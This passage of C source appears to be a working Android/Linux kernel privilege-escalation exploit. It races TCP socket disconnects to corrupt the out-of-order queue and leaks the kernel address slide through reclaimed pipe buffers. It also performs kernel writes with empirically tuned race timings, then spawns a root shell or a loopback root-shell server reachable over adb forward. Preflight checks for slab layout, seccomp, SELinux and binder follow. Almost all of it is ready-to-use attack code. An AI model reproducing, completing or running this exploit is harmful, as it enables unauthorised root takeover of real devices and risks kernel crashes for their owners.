        if (!wait_word(&old.armed, after_ms(BARRIER_TIMEOUT_MS))) {
            err = ETIMEDOUT;
            goto round_done;
        }
        busy_wait_us(cfg->delay_us);
        if (connect(victim_fd, &unspec, sizeof(unspec)) != 0) {
            err = errno;
            goto round_done;
        }
        morphed = true;
        start = now_ns() + cfg->lead_ns;
        deadline = after_ms(CONNECT_TIMEOUT_MS);
        vl.start_ns = start + cfg->v_lag_ns;
        ql.start_ns = start + cfg->q_lag_ns;
        vl.deadline_ns = deadline;
        ql.deadline_ns = deadline;
        atomic_store_explicit(&vl.go, 1, memory_order_release);
        atomic_store_explicit(&ql.go, 1, memory_order_release);
        {
            uint64_t dl = deadline;

            while (!(atomic_load_explicit(&vl.done, memory_order_acquire) &&
                     atomic_load_explicit(&ql.done, memory_order_acquire))) {
                if (g_interrupted || now_ns() >= dl) {
                    lanes_done = false;
                    break;
                }
                relax_cpu();
            }
            if (atomic_load_explicit(&vl.done, memory_order_acquire) &&
                atomic_load_explicit(&ql.done, memory_order_acquire))
                lanes_done = true;
        }
        if (!lanes_done) {
            atomic_store_explicit(&vl.cancel, 1, memory_order_release);
            atomic_store_explicit(&ql.cancel, 1, memory_order_release);
        }
        pthread_join(v_tid, NULL);
        v_joined = true;
        pthread_join(q_tid, NULL);
        q_joined = true;
        err = read_ooo_packets(victim_fd, &ooo);
        candidate_gate = ql.v_done && ql.peer_inflight_sampled &&
                         ql.peer_inflight_at_v && ooo != 0U;
        connected = vl.final_error == 0 && ql.final_error == 0;
        usable_gate = candidate_gate && connected && ql.l_before_v;
        if (usable_gate) {
            int shield = set_int_opt(victim_fd, IPPROTO_IPV6,
                                     IPV6_MINHOPCOUNT, 200);

            if (shield != 0) {
                fprintf(stderr, "[!] reset shield failed: %s\n",
                        strerror(shield));
            }
            if (!wait_word(&old.done, after_ms(BARRIER_TIMEOUT_MS)) ||
                atomic_load_explicit(&old.error, memory_order_acquire) !=
                    0) {
                err = EIO;
                goto round_done;
            }
            pthread_join(old_tid, NULL);
            old_joined = true;
            post_err = read_ooo_packets(victim_fd, &ooo_after);
            mem_err = read_sock_mem(victim_fd, &rmem, &backlog);
        }
        root_gate = usable_gate && post_err == 0 && ooo_after != 0U &&
                    mem_err == 0 && rmem == 0U && backlog == 0U;
        if (!root_gate)
            goto round_done;
        res->hazardous = true;
        res->victim_fd = victim_fd;
        res->q_fd = q_fd;
        res->old_fd = old.fd;
        res->attempt = attempt;
        res->victim_ooo = ooo;
        return 0;

round_done:
        if (v_started && !v_joined) {
            atomic_store_explicit(&vl.cancel, 1, memory_order_release);
            atomic_store_explicit(&vl.go, 1, memory_order_release);
            pthread_join(v_tid, NULL);
        }
        if (q_started && !q_joined) {
            atomic_store_explicit(&ql.cancel, 1, memory_order_release);
            atomic_store_explicit(&ql.go, 1, memory_order_release);
            pthread_join(q_tid, NULL);
        }
        if (old_started && !old_joined) {
            atomic_store_explicit(&old.cancel, 1, memory_order_release);
            atomic_store_explicit(&old.go, 1, memory_order_release);
            pthread_join(old_tid, NULL);
            old_joined = true;
        }
        if (morphed) {
            if (res->held_count >= MAX_ROUNDS) {
                fprintf(stderr, "[!] held rounds exhausted\n");
                break;
            }
            res->held[res->held_count].victim_fd = victim_fd;
            res->held[res->held_count].q_fd = q_fd;
            res->held[res->held_count].old_fd = old.fd;
            res->held_count++;
            victim_fd = -1;
            q_fd = -1;
            old.fd = -1;
            continue;
        }
        if (q_fd >= 0)
            close(q_fd);
        if (victim_fd >= 0)
            close(victim_fd);
        if (old_started && old.fd >= 0)
            close(old.fd);
    }
    return stopping() ? ETIMEDOUT : EAGAIN;
}

/* ---------------------------------------------------------- leak stage A */

struct aux_arg {
    struct tcp_pair *pair;
    int cpu;
    unsigned int b_len;
    unsigned int l_len;
    atomic_int ready, phase, b_done, release, error;
};

struct leak_stage {
    struct tcp_pair aux;
    struct aux_arg arg;
    pthread_t aux_tid;
    int (*pipes)[2];
    unsigned int pipes_made;
    bool aux_started, aux_joined;
    struct race_result race;
};

/* The peeked bytes start at page offset LEAK_LOST_SIZE (the L payload).
 * The pipe ring array reused the page from offset 0; the slot filled by
 * PIPE_FILL_LEN is slot 2, whose ops pointer sits at
 * 2 * pipe_buffer_size + pipe_buffer_ops_off. */
static int full_scan_leak_payload(int fd, uint64_t *candidate)
{
    unsigned char data[OOO_LEN];
    unsigned long off;
    uint64_t word;
    ssize_t n;

    memset(data, 0, sizeof(data));
    n = recv(fd, data, sizeof(data), MSG_PEEK | MSG_DONTWAIT);
    if (n < 0)
        return errno;
    off = 2UL * g_prof.pipe_buffer_size + g_prof.pipe_buffer_ops_off;
    if (off < LEAK_LOST_SIZE || ((off - LEAK_LOST_SIZE) & 7UL) != 0)
        return ENODATA;
    off -= LEAK_LOST_SIZE;
    if (n < (ssize_t)(off + sizeof(word)))
        return ENODATA;
    memcpy(&word, data + off, sizeof(word));
    *candidate = word;
    return 0;
}

static bool validate_slide(uint64_t leaked_ops, uint64_t *slide)
{
    uint64_t disp;

    if (leaked_ops < g_prof.sym_anon_pipe_buf_ops)
        return false;
    disp = leaked_ops - g_prof.sym_anon_pipe_buf_ops;
    if (disp < g_prof.slide_min || disp >= g_prof.slide_max ||
        (disp & (g_prof.slide_align - 1U)) != 0)
        return false;
    *slide = disp;
    return true;
}

static void *aux_thread(void *opaque)
{
    struct aux_arg *a = opaque;
    unsigned char lost[LEAK_LOST_SIZE];
    unsigned char behind[CRED_B_LEN];
    unsigned char byte;
    unsigned int blen = a->b_len ? a->b_len : OOO_LEN;
    unsigned int llen = a->l_len ? a->l_len : LEAK_LOST_SIZE;
    int err = 0, phase;

    err = pin_cpu(a->cpu);
    if (err)
        goto fail;
    memset(lost, 'L', sizeof(lost));
    memset(behind, 'B', blen);
    err = send_exact_once(a->pair->tx, lost, llen);
    if (err)
        goto fail;
    atomic_store_explicit(&a->ready, 1, memory_order_release);
    for (;;) {
        phase = atomic_load_explicit(&a->phase, memory_order_acquire);
        if (phase != 0)
            break;
        if (stopping()) {
            err = ETIMEDOUT;
            goto fail;
        }
        futex_wait_word(&a->phase, 0);
    }
    if (phase < 0) {
        atomic_store_explicit(&a->b_done, 1, memory_order_release);
        return NULL;
    }
    err = send_exact_once(a->pair->tx, behind, blen);
    if (err == 0)
        (void)recv(a->pair->rx, &byte, sizeof(byte),
                   MSG_PEEK | MSG_DONTWAIT);
    else
        atomic_store_explicit(&a->error, err, memory_order_release);
    atomic_store_explicit(&a->b_done, 1, memory_order_release);
    while (atomic_load_explicit(&a->release, memory_order_acquire) == 0)
        futex_wait_word(&a->release, 0);
    return NULL;

fail:
    atomic_store_explicit(&a->error, err ? err : EIO, memory_order_release);
    atomic_store_explicit(&a->ready, 1, memory_order_release);
    atomic_store_explicit(&a->b_done, 1, memory_order_release);
    return NULL;
}

static void cleanup_leak_miss(struct leak_stage *st)
{
    int rc;

    atomic_store_explicit(&st->arg.phase, -1, memory_order_release);
    futex_wake_word(&st->arg.phase);
    atomic_store_explicit(&st->arg.release, 1, memory_order_release);
    futex_wake_word(&st->arg.release);
    rc = pthread_join(st->aux_tid, NULL);
    if (rc != 0) {
        fprintf(stderr, "[!] aux join failed: %s\n", strerror(rc));
    }
    st->aux_joined = true;
    if (st->aux.tx >= 0) {
        close(st->aux.tx);
        st->aux.tx = -1;
    }
    if (st->aux.rx >= 0) {
        close(st->aux.rx);
        st->aux.rx = -1;
    }
}

static bool run_leak_stage(struct leak_stage *st, unsigned int stage_index,
                           const struct race_cfg *base, const struct sock_filter *filter,
                           int old_cpu, int morph_cpu, int v_cpu, int q_cpu,
                           uint64_t *slide_out)
{
    struct race_cfg cfg = *base;
    struct sockaddr unspec;
    struct linger abort_l = { .l_onoff = 1, .l_linger = 0 };
    uint64_t candidate = 0;
    unsigned int aux_ooo = 0, unacked = UINT_MAX, fd_budget, i;
    int err, queued = 0, t_err, result = 0;

    memset(st, 0, sizeof(*st));
    st->aux.tx = -1;
    st->aux.rx = -1;
    st->race.victim_fd = -1;
    st->race.q_fd = -1;
    st->race.old_fd = -1;
    memset(&unspec, 0, sizeof(unspec));
    unspec.sa_family = AF_UNSPEC;
    st->arg.pair = &st->aux;
    st->arg.cpu = q_cpu;
    st->arg.b_len = OOO_LEN;
    st->arg.l_len = LEAK_LOST_SIZE;
    atomic_init(&st->arg.ready, 0);
    atomic_init(&st->arg.phase, 0);
    atomic_init(&st->arg.b_done, 0);
    atomic_init(&st->arg.release, 0);
    atomic_init(&st->arg.error, 0);

    cfg.attempts = 1;
    cfg.delay_us = leak_delay_us[stage_index % LEAK_MAX_STAGES];
    cfg.port_offset = (uint16_t)((stage_index & 0x3ffU) * 32U);

    err = make_aux_pair(filter, &st->aux);
    if (err) {
        fprintf(stderr, "[!] leak aux pair: %s\n", strerror(err));
        return false;
    }
    t_err = pthread_create(&st->aux_tid, NULL, aux_thread, &st->arg);
    if (t_err) {
        fprintf(stderr, "[!] aux thread: %s\n", strerror(t_err));
        close(st->aux.tx);
        close(st->aux.rx);
        return false;
    }
    st->aux_started = true;
    if (!wait_word(&st->arg.ready, after_ms(BARRIER_TIMEOUT_MS)) ||
        atomic_load_explicit(&st->arg.error, memory_order_acquire) != 0) {
        fprintf(stderr, "[!] leak aux L prep failed\n");
        cleanup_leak_miss(st);
        return false;
    }
    if (ioctl(st->aux.rx, FIONREAD, &queued) != 0 || queued != 0) {
        fprintf(stderr, "[!] leak aux L filter state: queued=%d\n", queued);
        cleanup_leak_miss(st);
        return false;
    }

    err = run_race(&cfg, filter, old_cpu, morph_cpu, v_cpu, q_cpu,
                   &st->race);
    if (err) {
        cleanup_leak_miss(st);
        return false;
    }
    if (!st->race.hazardous) {
        cleanup_leak_miss(st);
        return false;
    }

    err = pin_cpu(q_cpu);
    if (err)
        goto quarantine;
    if (setsockopt(st->race.q_fd, SOL_SOCKET, SO_LINGER, &abort_l,
                   sizeof(abort_l)) != 0)
        goto quarantine;
    close(st->race.q_fd);
    st->race.q_fd = -1;
    atomic_store_explicit(&st->arg.phase, 1, memory_order_release);
    futex_wake_word(&st->arg.phase);
    (void)sched_yield();
    if (!wait_word(&st->arg.b_done, after_ms(BARRIER_TIMEOUT_MS)) ||
        atomic_load_explicit(&st->arg.error, memory_order_acquire) != 0) {
        fprintf(stderr, "[!] leak B reclaim failed\n");
        goto quarantine;
    }
    if (connect(st->race.victim_fd, &unspec, sizeof(unspec)) != 0) {
        fprintf(stderr, "[!] leak stale purge failed: %s\n", strerror(errno));
        goto quarantine;
    }
    fd_budget = budget_pipes();
    if (fd_budget < PIPE_LEAK_COUNT) {
        fprintf(stderr, "[!] pipe fd budget %u\n", fd_budget);
        goto quarantine;
    }
    st->pipes = calloc(PIPE_LEAK_COUNT, sizeof(*st->pipes));
    if (!st->pipes)
        goto quarantine;
    for (i = 0; i < PIPE_LEAK_COUNT; i++) {
        st->pipes[i][0] = -1;
        st->pipes[i][1] = -1;
    }
    st->pipes_made = create_pipes(st->pipes, PIPE_LEAK_COUNT);
    if (st->pipes_made != PIPE_LEAK_COUNT) {
        fprintf(stderr, "[!] pipe precreate %u/%u\n", st->pipes_made,
                PIPE_LEAK_COUNT);
        goto quarantine;
    }
    atomic_store_explicit(&st->arg.release, 1, memory_order_release);
    futex_wake_word(&st->arg.release);
    t_err = pthread_join(st->aux_tid, NULL);
    if (t_err) {
        fprintf(stderr, "[!] aux join: %s\n", strerror(t_err));
        goto quarantine;
    }
    st->aux_joined = true;

    read_ooo_packets(st->aux.rx, &aux_ooo);
    err = detach_filter(st->aux.rx);
    if (err) {
        fprintf(stderr, "[!] leak detach filter: %s\n", strerror(err));
        goto quarantine;
    }
    err = wait_queued(st->aux.rx, (int)(LEAK_LOST_SIZE + OOO_LEN),
                      after_ms(RETRANSMIT_TIMEOUT_MS));
    if (err) {
        fprintf(stderr, "[!] leak retransmit wait: %s\n", strerror(err));
        goto quarantine;
    }
    err = set_int_opt(st->aux.rx, IPPROTO_IP, 21 /* IP_MINTTL */, 200);
    if (err) {
        fprintf(stderr, "[!] leak minttl shield: %s\n", strerror(err));
        goto quarantine;
    }
    err = consume_exact(st->aux.rx, LEAK_LOST_SIZE);
    if (err) {
        fprintf(stderr, "[!] leak consume L: %s\n", strerror(err));
        goto quarantine;
    }
    err = wait_all_acked(st->aux.tx, after_ms(BARRIER_TIMEOUT_MS),
                         &unacked);
    if (err) {
        fprintf(stderr, "[!] leak acked wait: %s\n", strerror(err));
        goto quarantine;
    }
    for (i = 0; i < st->pipes_made; i++) {
        int sz = fcntl(st->pipes[i][1], F_SETPIPE_SZ, PIPE_LEAK_SIZE);

        if (sz != PIPE_LEAK_SIZE) {
            fprintf(stderr, "[!] pipe resize %u: rc=%d errno=%d\n", i, sz,
                    errno);
            goto quarantine;
        }
    }
    if (fill_pipes(st->pipes, st->pipes_made) != st->pipes_made) {
        fprintf(stderr, "[!] pipe fill incomplete\n");
        goto quarantine;
    }
    err = full_scan_leak_payload(st->aux.rx, &candidate);
    if (err) {
        fprintf(stderr, "[-] leak stage %u: payload scan %s\n", stage_index,
                strerror(err));
        result = -1;
        goto done_pipes;
    }
    if (!validate_slide(candidate, slide_out)) {
        fprintf(stderr,
                "[-] leak stage %u: candidate %#" PRIx64 " not a slide\n",
                stage_index, candidate);
        result = -1;
        goto done_pipes;
    }
    result = 1;
    printf("[+] KASLR leak: ops=%#" PRIx64 " slide=%#" PRIx64 "\n",
           candidate, *slide_out);
    fflush(stdout);

done_pipes:
    retire_pipes(st->pipes, st->pipes_made);
    close_pipes(st->pipes, st->pipes_made);
    free(st->pipes);
    st->pipes = NULL;
    return result == 1;

quarantine:
    fprintf(stderr, "[!] leak stage %u in hazardous state; parking\n",
            stage_index);
    fflush(stderr);
    for (;;)
        pause();
}

/* ------------------------------------------------------------------ main */

#include "stageb.inc"
#include "kread.inc"

static uint64_t read_cap_eff(void)
{
    FILE *f = fopen("/proc/self/status", "r");
    char line[256];
    uint64_t v = 0;

    if (!f)
        return 0;
    while (fgets(line, sizeof(line), f)) {
        if (!strncmp(line, "CapEff:", 7)) {
            (void)sscanf(line + 7, "%llx",
                         (unsigned long long *)&v);
            break;
        }
    }
    fclose(f);
    return v;
}

static int read_selinux_enforce(void)
{
    char c = 0;
    int fd = open("/sys/fs/selinux/enforce", O_RDONLY | O_CLOEXEC);

    if (fd < 0)
        return -1;
    if (read(fd, &c, 1) != 1) {
        close(fd);
        return -1;
    }
    close(fd);
    if (c == '0')
        return 0;
    if (c == '1')
        return 1;
    return -1;
}

/*
 * The sockets retained after a hazardous race must stay open until reboot;
 * closing the last reference can make the kernel traverse the stale OOO
 * tree from process exit.  Fork a tiny keeper before execing the root
 * payload.  It owns duplicates of every retained descriptor, closes its
 * stdio so adb/shell callers see EOF when the payload exits, and parks.
 */
static int start_hazard_keeper(void)
{
    pid_t pid = fork();

    if (pid < 0)
        return errno;
    if (pid > 0) {
        sb_log("[+] hazard keeper pid=%d (do not kill it; reboot to clean up)\n",
               (int)pid);
        return 0;
    }

    (void)setsid();
    alarm(0);
    (void)signal(SIGHUP, SIG_IGN);
    (void)signal(SIGINT, SIG_IGN);
    (void)signal(SIGTERM, SIG_IGN);
    (void)signal(SIGQUIT, SIG_IGN);
    (void)signal(SIGPIPE, SIG_IGN);
    (void)signal(SIGALRM, SIG_IGN);
    (void)signal(SIGUSR1, SIG_IGN);
    (void)signal(SIGUSR2, SIG_IGN);
    (void)signal(SIGCHLD, SIG_IGN);
    close(STDIN_FILENO);
    close(STDOUT_FILENO);
    close(STDERR_FILENO);
    for (;;)
        pause();
}

static char *const root_shell_env[] = {
    (char *)"PATH=/system/bin:/system/xbin:/vendor/bin:/data/local/tmp",
    (char *)"HOME=/data/local/tmp",
    (char *)"TERM=xterm-256color",
    (char *)"ANDROID_ROOT=/system",
    (char *)"ANDROID_DATA=/data",
    NULL
};

static void root_exec_shell(const char *command)
{
    alarm(0);
    (void)signal(SIGHUP, SIG_DFL);
    (void)signal(SIGINT, SIG_DFL);
    (void)signal(SIGTERM, SIG_DFL);
    (void)signal(SIGQUIT, SIG_DFL);
    (void)signal(SIGPIPE, SIG_DFL);
    (void)signal(SIGALRM, SIG_DFL);
    (void)signal(SIGUSR1, SIG_DFL);
    (void)signal(SIGUSR2, SIG_DFL);
    (void)signal(SIGCHLD, SIG_DFL);

    if (command) {
        char *const argv[] = {
            (char *)"sh", (char *)"-c", (char *)command, NULL
        };

        execve("/system/bin/sh", argv, root_shell_env);
        execve("/bin/sh", argv, root_shell_env);
    } else {
        char *const argv[] = { (char *)"sh", (char *)"-i", NULL };

        execve("/system/bin/sh", argv, root_shell_env);
        execve("/bin/sh", argv, root_shell_env);
    }
    sb_log("ROOT_SHELL exec failed errno=%d\n", errno);
    _exit(127);
}

static void root_exec_probe(void)
{
    pid_t pid = fork();
    int status = 0;

    if (pid < 0) {
        sb_log("ROOT_EXEC_PROBE fork failed errno=%d\n", errno);
        return;
    }
    if (pid == 0) {
        execl("/system/bin/sh", "sh", "-c",
              "id; grep -E '^(Uid|Gid|Cap)' /proc/self/status",
              (char *)NULL);
        _exit(127);
    }
    if (waitpid(pid, &status, 0) < 0) {
        sb_log("ROOT_EXEC_PROBE waitpid failed errno=%d\n", errno);
        return;
    }
    sb_log("ROOT_EXEC_PROBE rc=%d\n",
           WIFEXITED(status) ? WEXITSTATUS(status) : -1);
}

static _Noreturn void root_serve_loop(int port)
{
    struct sockaddr_in address;
    int listener;
    int one = 1;

    (void)signal(SIGPIPE, SIG_IGN);
    (void)signal(SIGCHLD, SIG_IGN);
    listener = socket(AF_INET, SOCK_STREAM | SOCK_CLOEXEC, 0);
    if (listener < 0) {
        sb_log("ROOT_SHELL_SERVER socket failed errno=%d\n", errno);
        for (;;)
            pause();
    }
    (void)setsockopt(listener, SOL_SOCKET, SO_REUSEADDR, &one, sizeof(one));
    memset(&address, 0, sizeof(address));
    address.sin_family = AF_INET;
    address.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
    address.sin_port = htons((uint16_t)port);
    if (bind(listener, (struct sockaddr *)&address, sizeof(address)) != 0 ||
        listen(listener, 8) != 0) {
        sb_log("ROOT_SHELL_SERVER bind/listen failed port=%d errno=%d\n",
               port, errno);
        for (;;)
            pause();
    }
    sb_log("[+] ROOT_SHELL_SERVER 127.0.0.1:%d ready; connect with "
           "`adb forward tcp:%d tcp:%d` + nc\n", port, port, port);
    for (;;) {
        int connection = accept(listener, NULL, NULL);
        pid_t child;

        if (connection < 0) {
            if (errno == EINTR)
                continue;
            usleep(10000);
            continue;
        }
        child = fork();
        if (child == 0) {
            close(listener);
            (void)dup2(connection, STDIN_FILENO);
            (void)dup2(connection, STDOUT_FILENO);
            (void)dup2(connection, STDERR_FILENO);
            if (connection > STDERR_FILENO)
                close(connection);
            root_exec_shell(NULL);
        }
        close(connection);
    }
}

static _Noreturn void root_handoff(const char *command, bool serve,
                                   int serve_port)
{
    uint64_t cap_eff = read_cap_eff();
    uint64_t cap_bnd = read_status_cap("CapBnd:");
    int se = read_selinux_enforce();
    int keep_err;

    sb_log("ROOT_OK uid=%d euid=%d gid=%d egid=%d CapEff=%#" PRIx64
           " CapBnd=%#" PRIx64 " enforce=%d\n",
           (int)getuid(), (int)geteuid(), (int)getgid(), (int)getegid(),
           cap_eff, cap_bnd, se);
    if (getuid() != 0 || geteuid() != 0) {
        sb_log("VERIFY_FAIL root ids uid=%d euid=%d\n",
               (int)getuid(), (int)geteuid());
        for (;;)
            pause();
    }
    write_root_proof();
    keep_err = start_hazard_keeper();
    if (keep_err != 0) {
        /* Without a keeper, execing would drop the last reference to the
         * hazardous sockets.  Stay parked instead of risking a panic. */
        sb_log("KEEPER_FAIL errno=%d; parking to retain hazardous fds\n",
               keep_err);
        for (;;)
            pause();
    }

    if (command)
        root_exec_shell(command);
    if (serve)
        root_serve_loop(serve_port);
    if (isatty(STDIN_FILENO) || isatty(STDOUT_FILENO))
        root_exec_shell(NULL);
    root_serve_loop(14444);
}

/* Stage B race timing pool.  Measured hazard rate (hazardous root per
 * try) over the full 960-combo sweep was ~15%; it rises to ~72% when
 * the dead knobs are dropped (delay >= 8, lead <= 30000, qlag <= 2000)
 * and vlag=2000 combos (which hazard but rarely reclaim) are excluded.
 * Fewer trials per write also keeps the run inside the clean-heap
 * window (docs: late-boot miss rate grows with cumulative trials). */
static int do_stage_b_write(uint64_t slide, uint64_t target, uint32_t delta,
                            const char *name, const struct sock_filter *filter,
                            const int cpus[RECLAIM_CPU_COUNT])
{
    static const unsigned int dly[11] = {
        8, 9, 10, 12, 14, 16, 18, 20, 24, 28, 32
    };
    static const uint64_t leads[3] = { 0, 10000, 30000 };
    static const uint64_t qlags[2] = { 0, 2000 };
    struct sb_timing_cfg {
        unsigned int dv;
        uint64_t lv;
        uint64_t qv;
    };
    /* Empirically best Stage B timings from the 5.31s shell run and the
     * two later 31-try runs.  The last successful timing from the
     * preceding write is tried first as well: Stage B writes run in the
     * same boot/CPU/reclaim state, so a config that just landed is often
     * still the best first shot. */
    static const struct sb_timing_cfg pref[] = {
        { 28, 0, 2000 },
        { 16, 30000, 0 },
        { 32, 10000, 2000 },
        { 18, 30000, 0 },
        { 28, 30000, 0 },
        { 32, 30000, 0 },
        { 24, 10000, 0 },
        { 32, 0, 2000 },
        { 24, 30000, 0 },
        { 18, 10000, 0 },
    };
    struct sb_timing_cfg order[66];
    unsigned int norder = 0, pi, oi, oj;
    unsigned int npref = (unsigned int)(sizeof(pref) / sizeof(pref[0]));
    static int last_valid;
    static struct sb_timing_cfg last_cfg;
    struct stage_b sb;
    unsigned int trial;

    sb_log("[*] write: %s target=%#" PRIx64 " delta=%#x\n", name, target,
           delta);
    if (last_valid)
        order[norder++] = last_cfg;
    for (pi = 0; pi < npref; pi++) {
        int dup = 0;

        for (oj = 0; oj < norder; oj++) {
            if (order[oj].dv == pref[pi].dv &&
                order[oj].lv == pref[pi].lv &&
                order[oj].qv == pref[pi].qv) {
                dup = 1;
                break;
            }
        }
        if (!dup)
            order[norder++] = pref[pi];
    }
    for (oi = 0; oi < 66U; oi++) {
        unsigned int idx = (oi * 53U) % 66U; /* stride coprime */
        struct sb_timing_cfg c = {
            dly[idx % 11U],
            leads[(idx / 11U) % 3U],
            qlags[(idx / 33U) % 2U],
        };
        int dup = 0;

        for (oj = 0; oj < norder; oj++) {
            if (order[oj].dv == c.dv && order[oj].lv == c.lv &&
                order[oj].qv == c.qv) {
                dup = 1;
                break;
            }
        }
        if (!dup)
            order[norder++] = c;
    }
    if (norder != 66U) {
        sb_log("VERIFY_FAIL SB timing order n=%u\n", norder);
        return 0;
    }
    sb_log("[*] SB timing order: %u preferred then legacy cycle\n", npref);
    for (trial = 0; trial < norder && !stopping(); trial++) {
        unsigned int slot = 400U + ((g_sb_slot++) % 891U);
        unsigned int dv = order[trial].dv;
        uint64_t lv = order[trial].lv;
        uint64_t qv = order[trial].qv;
        uint64_t vv = 0;
        int rc;

        if (trial == 0)
            prime_stage(cpus);
        sb_log("    try %u (slot=%u delay=%u lead=%" PRIu64
               " qlag=%" PRIu64 " vlag=%" PRIu64 ")\n",
               trial + 1, slot, dv, lv, qv, vv);
        rc = run_stage_b_once(&sb, slide, target, delta, filter, cpus, slot,
                              dv, lv, qv, vv);
        if (rc == 1) {
            last_cfg = order[trial];
            last_valid = 1;
            return 1;
        }
    }
    return 0;
}

#include "lateload.inc"
#include "appmode.inc"

/* Chain-buffer geometry check for the loaded profile: the fake sk_buff
 * and fclone_ref must fit inside the 448-byte option buffer, the binder
 * fingerprint fields inside the 96-byte peek, and the option allocation
 * inside the kmalloc-512 slab class. */
static int profile_geometry_check(void)
{
    unsigned long fake_off, fref_off;
    long pid_off, cred_off, self_off;

    if (g_prof.txopt_size > RTHDR_OPTLEN ||
        (unsigned long)g_prof.txopt_size + RTHDR_OPTLEN > 512UL)
        return -1;
    fake_off = (unsigned long)(g_prof.fclones_skb2_off - g_prof.txopt_size);
    fref_off = (unsigned long)(g_prof.fclones_ref_off - g_prof.txopt_size);
    if (fake_off + g_prof.skb_users_off + 4 > RTHDR_OPTLEN ||
        fref_off + 4 > RTHDR_OPTLEN)
        return -1;
    pid_off = (long)g_prof.binder_pid_off - (long)CRED_L_LEN;
    cred_off = (long)g_prof.binder_cred_off - (long)CRED_L_LEN;
    self_off = (long)g_prof.binder_self_off - (long)CRED_L_LEN;
    if (pid_off < 0 || pid_off + 4 > CRED_B_LEN ||
        cred_off < 0 || cred_off + 8 > CRED_B_LEN ||
        self_off < 0 || self_off + 16 > CRED_B_LEN)
        return -1;
    return 0;
}

static int preflight_status_u64(const char *key, unsigned long long *out)
{
    FILE *f = fopen("/proc/self/status", "r");
    char line[256];
    size_t key_len = strlen(key);

    if (!f)
        return -1;
    while (fgets(line, sizeof(line), f)) {
        char *p;

        if (strncmp(line, key, key_len) != 0)
            continue;
        p = line + key_len;
        while (*p == ' ' || *p == '\t')
            p++;
        if (sscanf(p, "%llu", out) == 1) {
            fclose(f);
            return 0;
        }
    }
    fclose(f);
    return -1;
}

static int preflight_slab(const char *wanted, unsigned long *obj_size,
                          unsigned long *objs_per_slab,
                          unsigned long *pages_per_slab)
{
    FILE *f = fopen("/proc/slabinfo", "r");
    char line[512], name[128];
    unsigned long active, total;

    if (!f)
        return -errno;
    while (fgets(line, sizeof(line), f)) {
        if (sscanf(line, "%127s %lu %lu %lu %lu %lu", name, &active,
                   &total, obj_size, objs_per_slab,
                   pages_per_slab) != 6)
            continue;
        if (strcmp(name, wanted) == 0) {
            fclose(f);
            return 0;
        }
    }
    fclose(f);
    return -ENOENT;
}

static long preflight_long_file(const char *path)
{
    FILE *f = fopen(path, "r");
    long value = -1;

    if (!f)
        return -1;
    if (fscanf(f, "%ld", &value) != 1)
        value = -1;
    fclose(f);
    return value;
}

/*
 * Non-destructive device readiness check.  It never touches the vulnerable
 * socket transition and exits before any race is started.
 */
static int run_preflight(int allowed_cpus, int old_cpu, int morph_cpu,
                         int v_cpu, int q_cpu)
{
    static const struct {
        const char *name;
        unsigned long obj_size;
        unsigned long objs_per_slab;
        unsigned long pages_per_slab;
    } expected_slabs[] = {
        { "skbuff_fclone_cache", 512, 32, 4 },
        { "kmalloc-1k", 1024, 32, 8 },
        { "kmalloc-2k", 2048, 16, 8 },
    };
    unsigned long long seccomp = ~0ULL;
    struct rlimit nofile;
    unsigned int i;
    int failures = 0, warnings = 0;
    int se, binder_fd;
    long pipe_max;
    struct stat st;
    int tracefs_present;

    printf("PREFLIGHT profile_release=%s page_size=%u\n",
           g_prof.release, g_prof.page_size);
    printf("PREFLIGHT identity uid=%d euid=%d gid=%d egid=%d\n",
           (int)getuid(), (int)geteuid(), (int)getgid(), (int)getegid());
    printf("PREFLIGHT cpus=%d selected old=%d morph=%d v=%d q=%d\n",
           allowed_cpus, old_cpu, morph_cpu, v_cpu, q_cpu);
    if (allowed_cpus < 4) {
        printf("PREFLIGHT cpus OK=0 (need at least 4)\n");
        failures++;
    } else {
        printf("PREFLIGHT cpus OK=1\n");
    }

    if (preflight_status_u64("Seccomp:", &seccomp) != 0) {
        printf("PREFLIGHT seccomp UNKNOWN (status unreadable)\n");
        warnings++;
    } else if (seccomp != 0ULL && getuid() != 0) {
        printf("PREFLIGHT seccomp OK=0 value=%llu (shell domain seccomp 0 required)\n",
               seccomp);
        failures++;
    } else {
        printf("PREFLIGHT seccomp OK=1 value=%llu\n", seccomp);
    }

    se = read_selinux_enforce();
    if (se < 0) {
        printf("PREFLIGHT selinux_readable OK=0\n");
        failures++;
    } else {
        printf("PREFLIGHT selinux_readable OK=1 enforce=%d\n", se);
    }

    binder_fd = open("/dev/binder", O_RDONLY | O_CLOEXEC);
    if (binder_fd < 0) {
        printf("PREFLIGHT binder OK=0 errno=%d\n", errno);
        failures++;
    } else {
        close(binder_fd);
        printf("PREFLIGHT binder OK=1\n");
    }

    for (i = 0; i < sizeof(expected_slabs) / sizeof(expected_slabs[0]); i++) {
        unsigned long obj_size = 0, objs_per_slab = 0, pages_per_slab = 0;
        int rc = preflight_slab(expected_slabs[i].name, &obj_size,
                                &objs_per_slab, &pages_per_slab);

        if (rc != 0) {
            printf("PREFLIGHT slab %s FAIL rc=%d\n",
                   expected_slabs[i].name, rc);
            failures++;
            continue;
        }
        if (obj_size != expected_slabs[i].obj_size ||
            objs_per_slab != expected_slabs[i].objs_per_slab ||
            pages_per_slab != expected_slabs[i].pages_per_slab) {
            printf("PREFLIGHT slab %s FAIL size=%lu objs/slab=%lu pages/slab=%lu (want %lu/%lu/%lu)\n",
                   expected_slabs[i].name, obj_size, objs_per_slab,
                   pages_per_slab, expected_slabs[i].obj_size,
                   expected_slabs[i].objs_per_slab,
                   expected_slabs[i].pages_per_slab);
            failures++;
        } else {
            printf("PREFLIGHT slab %s OK size=%lu objs/slab=%lu pages/slab=%lu\n",
                   expected_slabs[i].name, obj_size, objs_per_slab,
                   pages_per_slab);
        }
    }

    if (getrlimit(RLIMIT_NOFILE, &nofile) != 0) {
        printf("PREFLIGHT nofile_readable OK=0 errno=%d\n", errno);
        failures++;
    } else {
        int ok = nofile.rlim_max == RLIM_INFINITY ||
                 nofile.rlim_max >= 30000U;

        printf("PREFLIGHT nofile max=%llu OK=%d (need >=30000 for stage B)\n",
               (unsigned long long)nofile.rlim_max, ok);
        if (!ok)
            failures++;
    }

    pipe_max = preflight_long_file("/proc/sys/fs/pipe-max-size");
    if (pipe_max < 0) {
        printf("PREFLIGHT pipe_max_size UNKNOWN (read failed)\n");
        warnings++;
    } else if (pipe_max < 131072L) {
        printf("PREFLIGHT pipe_max_size FAIL value=%ld (need >=131072)\n",
               pipe_max);
        failures++;
    } else {
        printf("PREFLIGHT pipe_max_size OK value=%ld\n", pipe_max);
    }

